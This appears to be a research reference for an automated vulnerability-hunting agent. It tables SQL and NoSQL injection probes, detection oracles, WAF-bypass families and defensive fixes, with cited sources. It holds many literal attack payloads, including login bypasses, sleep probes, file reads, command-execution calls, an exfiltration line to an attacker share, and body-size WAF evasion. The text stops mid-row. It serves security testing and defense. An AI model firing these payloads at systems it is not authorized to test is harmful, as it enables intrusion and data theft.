# Injection — modern exploitation & reliable detection (2024–2026)

Research input for Metis recipe rows (`where` → situation / mistake / probe / kill) and for
`metis/skills/vulnerabilities/**`. Every row is shaped so a hunting agent can read it and write an
HTTP request: **technique | exact probe | oracle | positive control | kill mechanism | source + date**.

Compiled 2026-11-27. Sources were fetched on this run (index in §11); the snapshots under
`.zwork/research/src/` are the fetched copies, not the authority.

---

## 0. How to read this file

**Evidence tiers.** Each row carries a marker:

- `[V]` verified on this run against a primary source (vendor doc, RFC, man page, CVE/GHSA record, or
  the shipped rule file). Quoted or closely paraphrased from that source.
- `[I]` inferred — a consequence of verified facts plus protocol/database semantics. Reasoning inline.
  Do not ship an `[I]` row as a kill basis without lab confirmation.
- `[U]` UNVERIFIED — could not be sourced on this run. Kept only where the absence is operationally
  interesting, or where a common belief needs flagging as unproven.

**Row schema.** `probe` is the literal request fragment; `oracle` is what a real HTTP response shows;
`control` is the positive control proving the probe *can* detect the flaw in that stack (the part lint
rejects when missing); `kill` is the defensive mechanism, stated so the observation distinguishes
"mitigated" from "payload never arrived".

**On the word "kill".** Recipes use `kill` for the defensive mechanism, not "the exploit works". A kill
row must be falsifiable: it names the observation that appears if the mechanism were absent. Where the
honest answer is "this cannot be killed at the WAF layer, only at the sink", the row says so.

**Date discipline.** Vendor docs move. Each citation carries the fetch date (2026-11-27) and, where the
page states one, its own last-updated date. Version cutoffs are the boundary that matters, not "latest".

---

## 1. SQL injection in 2026 — where it actually hides

Classic `' OR 1=1--` in a login form is rare in new code and heavily signatured. What survives is SQL
that is *legitimately dynamic*: identifiers (ORDER BY, column names), JSON path operands, and ORM escape
hatches where the developer was told "use the raw API for the complex query". Second-order and async
paths survive because nobody points a scanner at the export job.

### 1.1 ORM escape hatches

| # | Technique | Exact probe | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 1.1.1 | **Prisma `$queryRaw` tagged template is safe; `$queryRawUnsafe` is not** `[V]` | `?q=x' AND 1=(SELECT 1)-- -` then `?q=x' AND 1=(SELECT 2)-- -`; then the delimiter set `' " \` \ )) , -- - /*`. | Identical status/body/length for tautology and contradiction, no driver error text, row count unchanged by a trailing `')`. | If the sink interpolates: tautology returns the full set, contradiction zero rows, or a driver error appears (`syntax error at or near`, SQLSTATE 42601). | `$queryRaw` is a tagged template that creates **prepared statements**; `$queryRawUnsafe` "with user inputs … you open up the possibility for SQL injection attacks". `$queryRaw` is still exploitable if the app concatenates into the template string or interpolates identifiers ("cannot be used for identifiers … or for SQL keywords"). | [Prisma raw queries](https://www.prisma.io/docs/orm/prisma-client/using-raw-sql/raw-queries), fetched 2026-11-27 |
| 1.1.2 | **Prisma identifier injection is the real hole** `[V]` | `?sort=name` vs `?sort=name,(SELECT 1)`; and `?sort=(CASE WHEN 1=1 THEN name ELSE id END)` vs `(CASE WHEN 1=0 …)`. | Row **order** differs between the `1=1` and `1=0` twins; or a 500 whose body names the raw query. | A `$queryRawUnsafe` template interpolating `sort` reshuffles order for the two CASE twins. | `$queryRaw` cannot take identifiers; the documented workaround is `$queryRawUnsafe(\`SELECT * FROM ${userTable}\`)` — exactly the injection. Kill = map `sort`/`direction` through an application-owned enum and paste literal `ASC`/`DESC`. | Same doc, "Dynamic table names in PostgreSQL": "you must use `$queryRawUnsafe`" |
| 1.1.3 | **Sequelize `literal()` / replacements vs bind** `[V]` | `?order=id` → `?order=id,(SELECT 1 FROM (SELECT SLEEP(0))x)`; plus the CASE twin in `ORDER BY`. | Replacements are escaped and **inserted into the SQL text** by Sequelize; bind parameters are sent **outside** the query text. Oracle = order change for `literal()`, latency shift for a value-position payload. | `literal()` + `(CASE WHEN 1=1 THEN id ELSE name END)` orders by id; the `1=0` twin orders by name. | `sequelize.query` replacements are "escaped and inserted into the query by sequelize before the query is sent"; bind parameters "are sent to the database outside the SQL query text". Kill = bind, never `literal()` for request-derived strings. | [Sequelize raw queries](https://sequelize.org/docs/v6/core-concepts/raw-queries/), page "last updated Oct 25, 2026", fetched 2026-11-27 |
| 1.1.4 | **SQLAlchemy `text()` without `bindparams`** `[V]` | `?q=1' AND 1=1-- -`, `?q=1' AND 1=2-- -`; then `?q=1;SELECT pg_sleep(3)-- -` where stacked queries are legal. | Tautology/contradiction row-count difference, or `pg_sleep` latency, or `sqlalchemy.exc.ProgrammingError` on a debug page. | `text("SELECT * FROM t WHERE id = " + q)` errors on `1'`; `text("… = :id").bindparams(id=q)` returns zero rows, no error. | `text()` "construct[s] … a textual SQL string directly" — it does not parse or bind. Safety comes only from `:name` placeholders bound via `.bindparams()`/`.params()`. | [SQLAlchemy `text()`](https://docs.sqlalchemy.org/en/20/core/sqlelement.html#sqlalchemy.sql.expression.text), fetched 2026-11-27 |
| 1.1.5 | **Django `raw()` / `extra()`** `[V]` | `?q=x' OR 1=1-- -` on a search view; for `extra()`: `?sort=name` plus a `select=`-derived column probe. `extra(select, where, params, tables, order_by, select_params)`. | `raw()` with `params` binds; without it the string is interpolated → `django.db.utils.ProgrammingError` or a widened set. `extra()` with a quoted placeholder (`'%s'`) is the documented-vulnerable shape. | The docs' own counter-example — `SELECT col FROM sometable WHERE othercol = '%s'` "# unsafe!" — returns every row for `' OR '1'='1`. | `raw()` protects only when `params` is passed. `extra()` is "a hook for injecting specific clauses", "we are no longer improving or fixing bugs for this method"; docs warn to escape via `params` and "must not quote placeholders". Kill = `RawSQL`/`annotate` with params, or `order_by` on an allowlisted field. | [Django raw SQL](https://docs.djangoproject.com/en/6.1/topics/db/sql/), [QuerySet.extra](https://docs.djangoproject.com/en/6.1/ref/models/querysets/#extra), fetched 2026-11-27 |
| 1.1.6 | **Hibernate HQL string concatenation** `[I]` | `?name=x' or 1=1 or ''='` against a `createQuery("from User where name='" + n + "'")` path; HQL rejects `--` comments, so use `' or '1'='1` / `' and '1'='2`. | Tautology returns all rows, contradiction none; parse errors surface as `QuerySyntaxException`/`SemanticException` naming the entity. | Concatenated HQL returns the full `User` list for `' or '1'='1`; `setParameter("n", n)` returns zero rows. | HQL is not SQL: no `UNION`, no stacked queries, no `information_schema`, no time functions by default — the only oracle is the boolean differential plus error text, and blind extraction must walk entity/field names. Kill = named parameters (`:n`) or Criteria API. | `[I]` — no Hibernate doc fetched this run; confirm in lab before shipping. |
| 1.1.7 | **TypeORM `.query()` with a template literal** `[I]` | `?q=x' AND 1=1-- -` / `1=2`; then `?q=x';SELECT pg_sleep(3)-- -`. | Row-set diff or latency; Postgres driver error strings (`error: syntax error at or near`). | `.query('SELECT * FROM u WHERE n = \'' + q + '\'')` errors on `x'`; `.query('… = $1', [q])` returns zero rows. | Same rule as any driver: the array form binds, the template literal is text. | `[U]` doc not retrieved (404); inferred from `pg` binding semantics. |

**Why this matters for the ladder.** 1.1.1–1.1.7 all fail `UNION`/`AND`/`OR` probes when only the
*identifier* position is injectable. A hunter that only throws `' OR 1=1-- -` at 1.1.2/1.1.3 reports a
false negative. The identifier test is the CASE twin, and the oracle is **row order**, not row count.

### 1.2 JSON / JSONB path operators

| # | Technique | Exact probe | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 1.2.1 | **Postgres `->>` / `#>>` operand injection** `[V]` | Legit `?k=status`. Probe `?k=status' OR '1'='1`, `?k=status#>>'{a}'`, `?k=x')) OR 1=1-- -`. | `->>`/`#>>` take **text** and **text[]** operands. Bound operand → a quote is just a key that does not exist: same empty result as a random key, no SQLSTATE. Concatenated → the quote closes the literal: `42601` or a widened set. | A concatenated key returns `syntax error at or near "OR"` (42601) or all rows for the tautology. | Bind key and path array as parameters, or allowlist keys. Kill-observation: injected key ≡ nonexistent key byte-for-byte, while the benign key still returns its rows. | [Postgres JSON functions](https://www.postgresql.org/docs/current/functions-json.html) (`jsonb ->> text → text`; `#>> text[] → text`), fetched 2026-11-27 |
| 1.2.2 | **Postgres JSON path silent-NULL trap** `[V]` | `?k=doesnotexist` and `?k=status'`. | "The field/element/path extraction operators return **NULL, rather than failing**, if the requested field/element/path does not exist." A bound implementation and a broken one can both look empty. | The discriminator is the **syntax** probe (`'`, `))`, `#>>'{a}'`): only a concatenated sink yields a parser error, and only a concatenated sink lets `#>>` change the result set. | Biggest false-negative trap in JSON SQLi: "empty result" proves nothing. Kill must be asserted on the delimiter probe set, never on a missing key. | Same doc, note on NULL-returning extraction operators |
| 1.2.3 | **MySQL `JSON_EXTRACT` path injection** `[I]` | `?k=$.status` → `?k=$.status' OR 1=1-- -`, `?k=$."')).`; `?k=$[*]` to test path grammar acceptance. | MySQL raises `ERROR 3143 (42000): Invalid JSON path expression` for malformed paths — a distinct oracle that names the path, not a generic 500. | Concatenated path `$."'` produces 3143 with the payload echoed inside the quoted path. | Treat 3143 as the oracle; kill = bind the path, or validate `$.\w+`. `[I]`: MySQL parses the path at execution, so error text is more reliable than row count. | [MySQL JSON search functions](https://dev.mysql.com/doc/refman/8.0/en/json-search-functions.html), fetched 2026-11-27; error text `[I]` |
| 1.2.4 | **SQLite `json_extract` path** `[I]` | `?k=$.a` → `?k=$.a')`, `?k=$.a'\|\|(SELECT 1)-- -`. | SQLite is permissive: a bad path often returns NULL instead of erroring, so the oracle must be a **boolean differential on row count** via the wrapped `') OR 1=1-- -`. | Concatenated: `json_extract(doc,'$.a'\|\|(SELECT …))` visibly changes the extracted value. | Same NULL-vs-error trap as 1.2.2; never accept "no error" as mitigation. | `[U]` — JSON1 semantics inferred, no JSON1 page fetched |

### 1.3 ORDER BY, LIMIT and other identifier positions

| # | Technique | Exact probe | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 1.3.1 | **ORDER BY CASE twin** `[V]` | `?sort=name` baseline; `?sort=(CASE WHEN (1=1) THEN name ELSE id END)`; then the `(1=0)` twin. | The twins produce **different row orders** (name-ordered vs id-ordered), both 200. The canonical identifier oracle; survives `UNION`/`AND` being blocked. | A concatenating sink gives exactly that flip; an allowlist returns 400 listing accepted values, or a body byte-identical to `?sort=name`. | Map to a fixed enum → literal column name + literal `ASC`/`DESC`; both twins then behave identically and latency stays in the baseline band. | CRS 942230 matches `case when … then` in ARGS: [CRS 942](https://github.com/coreruleset/coreruleset/blob/main/rules/REQUEST-942-APPLICATION-ATTACK-SQLI.conf), fetched 2026-11-27. Recipe precedent: `sql_injection.yaml` where[0] |
| 1.3.2 | **ORDER BY subquery timing** `[I]` | `?sort=id,(SELECT 1 FROM pg_sleep(3))`; MySQL `?sort=id,(SELECT SLEEP(3))`. | ~3 s latency shift vs a `SLEEP(0)` twin. On MySQL 8 the query cache no longer masks repeats (removed — 1.4.1), so repeats are honest. | Concatenated sort shifts the latency mode by ~3 s; allowlisted sort shows no shift and the parameter is rejected or ignored. | Allowlist. Note ORDER BY subqueries are legal in MySQL/Postgres but not in a `UNION`-shaped context — which is why hunters miss it. | `[I]`; query-cache removal: [MySQL 8.0 nutshell](https://dev.mysql.com/doc/refman/8.0/en/mysql-nutshell.html) |
| 1.3.3 | **LIMIT/OFFSET integer context** `[I]` | `?limit=10` → `?limit=10,(SELECT 1)`; `?limit=1,1` to test comma acceptance. | MySQL `LIMIT n,m` is legal, so `?limit=1,1` returning a different page size is the tell; a cast-to-int layer returns the default page. | Concatenated LIMIT accepts `1,1` and returns one row starting at offset 1. | Cast to int server-side (`parseInt` + range clamp); never interpolate. `PROCEDURE ANALYSE()` was **removed in MySQL 8.0** — that old trick is dead. | `[I]` + MySQL 8 removal list (1.4.1) |

### 1.4 Dialect facts that change the payload set

| # | Fact | Why the hunter cares | Source + date |
|---|---|---|---|
| 1.4.1 | **MySQL 8 removed `INFORMATION_SCHEMA.GLOBAL_VARIABLES / SESSION_VARIABLES / GLOBAL_STATUS / SESSION_STATUS`** and renamed InnoDB views `INNODB_SYS_TABLES` → `INNODB_TABLES` (etc., as of 8.0.3). Also removed: the query cache (`SQL_CACHE`, `query_cache_*`) and `PASSWORD()`. | Every `UNION SELECT … FROM information_schema.GLOBAL_STATUS` payload and every `INNODB_SYS_TABLES` name in a 5.7-era cheat sheet returns `ERROR 1109 unknown table` on 8.x. Reading "table does not exist" as "not injectable" is a false negative. Replacements: `performance_schema.global_variables`, `performance_schema.global_status`, `mysql.innodb_table_stats`. | [MySQL 8.0 nutshell](https://dev.mysql.com/doc/refman/8.0/en/mysql-nutshell.html), fetched 2026-11-27 — "These tables are removed: GLOBAL_VARIABLES, SESSION_VARIABLES, GLOBAL_STATUS, SESSION_STATUS. Use the corresponding Performance Schema tables instead." |
| 1.4.2 | **`/*!` version comments are executable SQL; the gate is `Mmmrr`** | `/*!50000UNION*/` runs on ≥5.0.00; `/*!80000…*/` only on ≥8.0.0. Since 8.0.34 a missing whitespace after the version number raises a warning (enforcement planned), so `/*!50000SELECT*/` is the shape that still parses. | [MySQL comments](https://dev.mysql.com/doc/refman/8.0/en/comments.html), fetched 2026-11-27 — "MySQL Server parses and executes the code within the comment"; version format `Mmmrr`; "Beginning with MySQL 8.0.34 … triggers a warning" |
| 1.4.3 | **Postgres `COPY … PROGRAM` needs superuser or `pg_execute_server_program`** | `COPY (SELECT '') TO PROGRAM 'id'` is **not** available to a normal app role. Roles: `pg_read_server_files`, `pg_write_server_files`, `pg_execute_server_program`. So "Postgres → RCE via COPY TO PROGRAM" is a *privilege-escalation* claim and must be probed as one. | [Postgres COPY](https://www.postgresql.org/docs/current/sql-copy.html), fetched 2026-11-27 — "only allowed to database superusers or users who are granted one of the roles pg_read_server_files, pg_write_server_files, or pg_execute_server_program" |
| 1.4.4 | **MSSQL `xp_cmdshell` is off by default and gated on `sysadmin`/`CONTROL SERVER`** | Non-sysadmin callers run through the `##xp_cmdshell_proxy_account##` credential, or fail. Probe order: `SELECT IS_SRVROLEMEMBER('sysadmin')` → `SELECT value_in_use FROM sys.configurations WHERE name='xp_cmdshell'` → only then `EXEC xp_cmdshell`. | [xp_cmdshell](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-cmdshell-transact-sql), fetched 2026-11-27 |
| 1.4.5 | **MSSQL `OPENROWSET` ad-hoc access is refused by default** | Remote OLE DB access requires `Ad Hoc Distributed Queries` enabled **and** the provider's `DisallowAdhocAccess` set to 0. The `OPENROWSET(BULK '\\attacker\share\x')` exfil/NTLM-leak primitive fails closed on modern builds. | [OPENROWSET](https://learn.microsoft.com/en-us/sql/t-sql/functions/openrowset-transact-sql), fetched 2026-11-27 — "only when the DisallowAdhocAccess registry option is explicitly set to 0 … and the Ad Hoc Distributed Queries advanced configuration option is enabled. When these options aren't set, the default behavior doesn't allow for ad hoc access." |
| 1.4.6 | **SQLite `load_extension()` is off unless the host enabled it** | "For security reasons, extension loading is turned off by default"; requires `sqlite3_db_config(db, SQLITE_DBCONFIG_ENABLE_LOAD_EXTENSION, 1, NULL)`; can be compiled out with `SQLITE_OMIT_LOAD_EXTENSION`. The CLI shell *does* enable it. | [SQLite loadable extensions](https://www.sqlite.org/loadext.html), page updated 2025-11-13, fetched 2026-11-27 |
| 1.4.7 | **MySQL `LOAD_FILE`/`INTO OUTFILE` need `FILE`; `secure_file_priv` narrows the directory** | A `UNION SELECT LOAD_FILE('/etc/passwd')` returning NULL is the *expected* result on a hardened account, not evidence of no injection. Probe `SELECT @@secure_file_priv` and `SHOW GRANTS` first. | [MySQL privileges](https://dev.mysql.com/doc/refman/8.0/en/privileges-provided.html), fetched 2026-11-27 |


### 1.5 Second-order and async paths

| # | Technique | Exact probe | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 1.5.1 | **Second-order via stored field → export/report job** `[V]` | Write a marker into a profile field: `MetisCanary'\|\|(SELECT version())\|\|'` (Postgres), `MetisCanary'\|\|@@version\|\|'` (MySQL), `MetisCanary'+(SELECT @@version)+'` (MSSQL). Then trigger the CSV/PDF export and open the **exported cell**. | The version string appears inside the exported cell where the literal marker was, or the job fails with a syntax error naming the generated SQL. Benign run: the cell contains the literal marker. | A concatenating reader substitutes the version string into the cell; a binding reader keeps `MetisCanary'\|\|(SELECT version())\|\|'` verbatim. | Bind the stored value on read, or render as an escaped data cell. Kill-observation must be taken **from the export artifact**, not the write response — the write is usually parameterized and looks clean. | OWASP cheat sheet (binding applies to data "from an HTTP request, another service, or previously stored data"); recipe precedent `sql_injection.yaml` where[3] |
| 1.5.2 | **Second-order via log/audit table read back into a query** `[I]` | Put the payload in `User-Agent` (stored in an access log), then trigger the admin "top user agents" report. | The report shows the version string or an error; the *storing* request returned 200 clean. | A concatenating report query echoes the evaluated subquery; a bound one prints the raw UA. | Same as 1.5.1. Most-missed class because scanners never replay the read path. | `[I]`; see §9 |
| 1.5.3 | **Async job execution** `[I]` | For any write that enqueues (import, webhook, email, thumbnail), send the marker then poll the **job status/output artifact** for 30–300 s. | Oracle is a state change in the job record (`failed` with a SQL error, or `completed` with substituted data), not the HTTP response. | A worker that concatenates fails with SQLSTATE in `last_error`; a binding worker completes with the literal. | Parameter binding in the worker; and expose job errors to the hunter (or the class is untestable). | `[I]` |

### 1.6 Time-based oracles that survive connection pooling

Two independent problems:

1. **Pooling does not defeat a per-statement `SLEEP`/`pg_sleep`.** The delay is inside the statement, and
   the HTTP response cannot return until the statement completes. Pooling defeats *stateful* tricks
   (temp tables, `SET LOCAL`, advisory locks held across requests), not per-statement delay.
2. **Noise defeats single-sample timing.** This is where most recipes are wrong.

| # | Technique | Exact probe | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 1.6.1 | **Per-statement delay, dialect set** `[V]` | MySQL `?id=1 AND SLEEP(3)`, `?id=1 AND IF(1=1,SLEEP(3),0)`; Postgres `?id=1;SELECT pg_sleep(3)--` or `?id=1 AND 1=(SELECT 1 FROM pg_sleep(3))`; MSSQL `?id=1;WAITFOR DELAY '0:0:3'--`; Oracle `dbms_pipe.receive_message(('a'),3)`. | A ~3 s mode shift vs a `SLEEP(0)`/`pg_sleep(0)` twin measured in the same connection-reuse window. | The `SLEEP(0)` twin returns in baseline; the `SLEEP(3)` twin returns ≥2.7 s later, repeatedly. | Kill = statement timeout / query governor below the probe delay (then the response is a 500 or timeout page — itself an oracle), or a WAF rule on `sleep(`/`benchmark(`. CRS 942160 targets exactly `sleep\s*?\(.*?\)\|benchmark\s*?\(.*?\,.*?\)`. | [PortSwigger blind SQLi](https://portswigger.net/web-security/sql-injection/blind); [CRS 942160](https://github.com/coreruleset/coreruleset/blob/main/rules/REQUEST-942-APPLICATION-ATTACK-SQLI.conf), fetched 2026-11-27 |
| 1.6.2 | **Statistical method** `[I]` (method `[V]`) | Interleave `N` baseline and `N` sleep requests, alternating (not blocked); discard the first 2 of each as warm-up; compare **medians** with a robust z. | Sleep median ≥ delay × 0.9; baseline stays inside its own IQR. Report `z = (median_sleep − median_base) / (1.4826 × MAD_pooled)`. | A known-slow endpoint (`?id=1 AND SLEEP(1)`) gives z ≫ 3; `SLEEP(0)` gives z < 1. | Kill = delay below measured jitter (then the oracle is unmeasurable → report "inconclusive", never "clean"). | `[I]` robust statistics; Metis' own contract is `verify_timing_differential` with **z ≥ 3.0** (`metis/agents/prompts/system_prompt.jinja:300`) |
| 1.6.3 | **How many samples, concretely** `[I]` | With single-request jitter σ and delay Δ, separation in σ units is `Δ/σ`. From `SE_median ≈ 1.253σ/√N` and requiring `Δ / (1.253σ√(2/N)) ≥ 3`, you need roughly `N ≥ 9·(σ/Δ)²` per arm. | Worked: σ = 40 ms, Δ = 3000 ms → `N ≥ 0.002` → **1 sample suffices**; σ = 800 ms, Δ = 500 ms → `N ≥ 23` per arm. | Checkable against any lab run: measure σ from 10 baseline samples, compute N, re-run, confirm z. | If `N` exceeds the request budget, output "timing oracle not separable at this delay" — do not lower z. | `[I]` arithmetic; consistent with the z ≥ 3.0 contract |
| 1.6.4 | **Pooling false positive: first-request cold start** `[I]` | Compare request 1 vs request 5 of the *same* payload, plus a `SLEEP(0)` first request. | Cold-start latency (TLS, JIT, plan cache) can mimic a 2–3 s delay once. | A true sleep reproduces on requests 2..N; a cold start does not. | Discard the first sample of each arm and re-measure. Removes most false timing positives. | `[I]` |
| 1.6.5 | **MySQL 8 query cache no longer masks repeats** `[V]` | Same `SLEEP(3)` request twice in a row. | On 5.7 with the query cache on, the second identical `SELECT` could be served from cache (no delay) — a classic false negative. On 8.x the cache is gone, so both delay. | 5.7 + cache: second request fast; 8.x: both ~3 s. | Not a mitigation — a version-dependent oracle caveat for any 5.7 target. | [MySQL 8.0 nutshell](https://dev.mysql.com/doc/refman/8.0/en/mysql-nutshell.html), fetched 2026-11-27 |

### 1.7 WAF-bypass families — what still works, and against whom

**"WAF bypass" is a property of a specific ruleset version, not of a payload.** Below, "still works"
means "not covered by the shipped OWASP CRS rule set fetched today" — the best available proxy for a
modern managed WAF. Vendor-specific gaps are called out separately.

| # | Family | Exact probe | Oracle | Positive control | Status / kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 1.7.1 | **MySQL versioned comments `/*!50000…*/`** | `?id=1/*!50000UNION*//*!50000SELECT*/1,2,3-- -`; `?id=1/*!80000AND*/1=1`. | On MySQL the body executes; on a non-MySQL backend it is a comment, so the request stays syntactically valid but inert — a useful dialect discriminator. | `?id=1/*!50000UNION*/…` returns 3 columns on MySQL, an error on Postgres. | **Partially blocked.** CRS has a dedicated rule 942500 matching `/\*[\s\x0b]*?[!\+](?:…)?\*/` ("Detect MySQL in-line comments … can be used to bypass SQLi detection"), and 942440 catches bare `/*!`/`*/`. So it is *not* a reliable CRS bypass in 2026 — it is a reliable *dialect probe*. | [CRS 942](https://github.com/coreruleset/coreruleset/blob/main/rules/REQUEST-942-APPLICATION-ATTACK-SQLI.conf) (942500, 942440), fetched 2026-11-27; semantics per [MySQL comments](https://dev.mysql.com/doc/refman/8.0/en/comments.html) |
| 1.7.2 | **JSON-wrapped payloads** | `POST /api/q {"id":"1' OR '1'='1"}` vs `{"id":"1' OR '1'='1\"}"}`; plus the Claroty JSON-in-SQL shapes. | WAF 403 on the plain form, 200 + SQL error/row-widening on the JSON-wrapped form. | The plain form is blocked and the wrapped form reaches the sink — that difference *is* the proof the WAF parses the body as form data rather than JSON. | **Partially blocked, vendor-dependent.** CRS added explicit coverage: 942550 detects "SQL syntax that could be used as a bypass technique. Referring to this research: claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf"; 942540/942550 match `json_extract(...)` and `->>`/`#>` shapes. The original research (2022-12-08) found a generic bypass across major vendors — **assume CRS-default deployments now cover it; still live on unpatched appliances.** | CRS 942550 comment + regex, fetched 2026-11-27; [Claroty Team82 "JS-on, security-OFF"](https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf), published 2022-12-08 |
| 1.7.3 | **Whitespace alternatives `/**/` and `%0a`** | `?id=1/**/UNION/**/SELECT/**/1,2,3`; `?id=1%0aUNION%0aSELECT%0a1,2,3`. | Both are legal SQL whitespace; the sink executes either. Oracle = the union output. | Plain `UNION SELECT` is 403; the `/**/`-split form is 200 with union output → bypass confirmed. | **Mostly blocked.** CRS normalises comments before matching and matches on `[\s\x0b]` throughout, so `/**/` and `%0a` collapse to whitespace first; `%0b` is covered explicitly. The rules that actually carry `t:replaceComments` are **942130, 942131, 942160, 942350, 942540, 942560**, plus `t:removeCommentsChar` on **942190**; 942440 separately matches the literal `/*!` and `*/` sequences outright (its own comment block lists `/*!50000or*/1='1` and `0/**/union/*!50000select*/` as examples). Treat as fallback, never primary. | CRS rule file: transforms per rule (`t:none,t:urlDecodeUni,t:replaceComments`); rule 942440 regex; all regexes use `[\s\x0b]`. Fetched 2026-11-27 |
| 1.7.4 | **HTTP parameter pollution** | `?id=1&id=1' OR '1'='1` — and, critically, the opposite order `?id=1' OR '1'='1&id=1`. | Oracle depends on framework precedence ("first wins" vs "last wins"). A WAF that inspects only the first value sees a clean `1`. | Put the payload where the app *uses* it but the WAF *ignores* it: if the app takes the last value, `?id=1&id=<payload>` executes while the WAF saw `1`. | **Ruleset-dependent.** CRS inspects `ARGS` (all values, both names) on most 942 rules, so CRS-default deployments see both. Weaker/older WAFs keyed on the first occurrence do not. A parser-differential technique: success is evidence about the WAF's parameter model, not about SQL. | `[I]` from CRS variable lists (`ARGS_NAMES\|ARGS`); fetched 2026-11-27. Framework precedence `[I]` — confirm per target |
| 1.7.5 | **Multipart and chunked bodies** | `Content-Type: multipart/form-data; boundary=x` with the payload in a part named `id`; and `Transfer-Encoding: chunked` with the payload split across chunks. | The sink receives the payload; a WAF that only parses `application/x-www-form-urlencoded` never sees it. Oracle = normal SQL behaviour with **no 403**. | Plain urlencoded → 403; multipart → 200 + SQL error. | **Partially blocked.** CRS's `REQUEST_BODY` handling covers multipart in ModSecurity v2.9+/libmodsecurity3, so CRS-default deployments generally see it. Chunked is where gaps persist when a proxy de-chunks inconsistently with the WAF (request-smuggling-adjacent) — pair with a smuggling check. | `[I]` — no vendor doc fetched stating "we do not parse chunked"; confirm per target |
| 1.7.6 | **Unicode / overlong / fullwidth** | `?id=1%EF%BC%87%20OR%201%3D1` (fullwidth apostrophe), `?id=1%C0%A7` (overlong), `?id=%u0027`. | If the app decodes `%u0027`/fullwidth to `'` **after** the WAF inspected the raw bytes, the sink sees a quote the WAF did not. Overlong UTF-8 is rejected by modern runtimes → expect a 400 from the *app*, not the WAF. | Fullwidth/`%u` variant reaches the sink (SQL error) while the ASCII quote is 403. | **Mostly dead.** Overlong UTF-8 is invalid per RFC 3629; `%u` decoding is IIS/legacy-only. CRS runs `t:urlDecodeUni`, so CRS-default deployments normalise it. Keep only the **fullwidth→NFKC** case and only for apps that NFKC-normalise *after* the WAF. | `[I]` + CRS transform lists (`t:urlDecodeUni`), fetched 2026-11-27 |
| 1.7.7 | **Body-size / truncation bypass** | Put 200 KB of benign JSON before the payload: `{"pad":"AAAA…(200KB)","id":"1' OR '1'='1"}`. | The WAF inspects only up to its body limit; the sink parses the whole body. Oracle = 200 + SQL behaviour while the short request with the same payload is 403. | Short payload → 403; padded payload → 200 + SQL error. | **Still works, and the vendors document it.** Cloudflare managed rules inspect "up to a maximum size … Enterprise … 128 KB … Free plan … 1 MB" and expose `http.request.body.truncated` for exactly this. AWS WAF: ALB "first 8 KB … up to 64 KB"; CloudFront/API Gateway "first 16 KB … up to 64 KB". **~64–128 KB is the practical ceiling**; mitigated only by an explicit "block oversize body" rule. | [Cloudflare managed rules — Maximum body size](https://developers.cloudflare.com/waf/managed-rules/), fetched 2026-11-27; [AWS WAF oversize components](https://docs.aws.amazon.com/waf/latest/developerguide/waf-oversize-request-components.html), fetched 2026-11-27 |

**Which families are blocked by Cloudflare / Akamai / AWS WAF** — fair summary `[I]`:

- *Cloudflare*: ships the OWASP CRS as the "Cloudflare OWASP Core Ruleset" plus its own managed ruleset,
  so everything CRS covers (1.7.1, 1.7.3, 1.7.6, and the documented JSON shapes of 1.7.2) is covered by
  default; 1.7.7 is explicitly a *known* limit with a documented `body.truncated` signal.
  [Source](https://developers.cloudflare.com/waf/managed-rules/), fetched 2026-11-27.
- *AWS WAF*: the SQLi managed rule group inspects "the request body up to the body size limit"; the
  documented limit is 8 KB (ALB default) / 16 KB (CloudFront, API GW) up to 64 KB — so 1.7.7 is the
  strongest family against AWS WAF by design.
  [Source](https://docs.aws.amazon.com/waf/latest/developerguide/waf-oversize-request-components.html).
- *Akamai*: `[U]` — no primary doc retrieved this run stating the body-inspection ceiling or SQLi
  attack-group coverage. **Do not assert Akamai behaviour from this file.**

> **Test the WAF with a benign-grammar payload first.** Send `?id=1 AND 1=1` (a tautology no app should
> error on). If 403, the WAF parses SQL and you are in bypass-research territory; if 200, the WAF is not
> the obstacle and every bypass family above is wasted requests.

---

## 2. NoSQL injection

### 2.1 MongoDB

| # | Technique | Exact probe | Oracle | Positive control | Kill mechanism | Source + date |
|---|---|---|---|---|---|---|
| 2.1.1 | **Operator injection in a JSON body** `[V]` | `{"username":"admin","password":{"$ne":""}}`; then `{"$gt":""}`, `{"$regex":"^a"}`, `{"$in":["x","y"]}`. | Login succeeds (200 + session cookie) where `{"password":"wrong"}` gives 401. With `$regex` the oracle is a **timing/content side channel**: `{"$regex":"^a"}` authenticates only if the stored password starts with `a`. | `{"password":{"$ne":""}}` authenticates; `{"password":{"$ne":"x"}}` (still a non-empty match) authenticates; the plain wrong password does not. | Reject non-string types before building the filter: "Validate the expected scalar type before constructing the filter; do not pass client-supplied objects through" (OWASP), because "MongoDB interprets `{ name: { $ne: "" } }` as a not-equal query" even though the driver builds the query object safely. | [OWASP NoSQL Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/NoSQL_Security_Cheat_Sheet.html), fetched 2026-11-27 |
| 2.1.2 | **`$where` JS execution — "disabled since 4.4" is FALSE, "deprecated in 8.0" is the real status** `[V]` | `{"$where":"this.username=='admin' && sleep(5000)"}` or `{"$where":"return true"}` in a query body. | Successful auth / all-documents return, or a 5 s latency shift from the JS `sleep()` available in the `$where` sandbox. | A `$where` that evaluates `return false` returns no documents while the `return true` twin returns all — proving JS ran. | **Server-side scripting is ENABLED by default** — `$where` docs: "To use `$where` (or `$function`, `$accumulator`, or `mapReduce`), you must have server-side scripting enabled (**default**)". The config option is `security.javascriptEnabled`, **`_Default_: true`**. **Deprecated, not removed**: "Starting in MongoDB 8.0, server-side JavaScript functions (`$accumulator`, `$function`, `$where`) are deprecated. MongoDB **logs a warning** when you run these functions." So on 8.0+ the primitive still fires but is now *noisy* — which is a detection lever, not a mitigation. Kill = set `security.javascriptEnabled: false` or start with `--noscripting`; then `$where` cannot run at all. | [`$where`](https://www.mongodb.com/docs/manual/reference/operator/query/where/) ("JavaScript Enablement") and [configuration options](https://www.mongodb.com/docs/manual/reference/configuration-options/) (`security.javascriptEnabled`, `_Default_: true`, "Server-side JavaScript 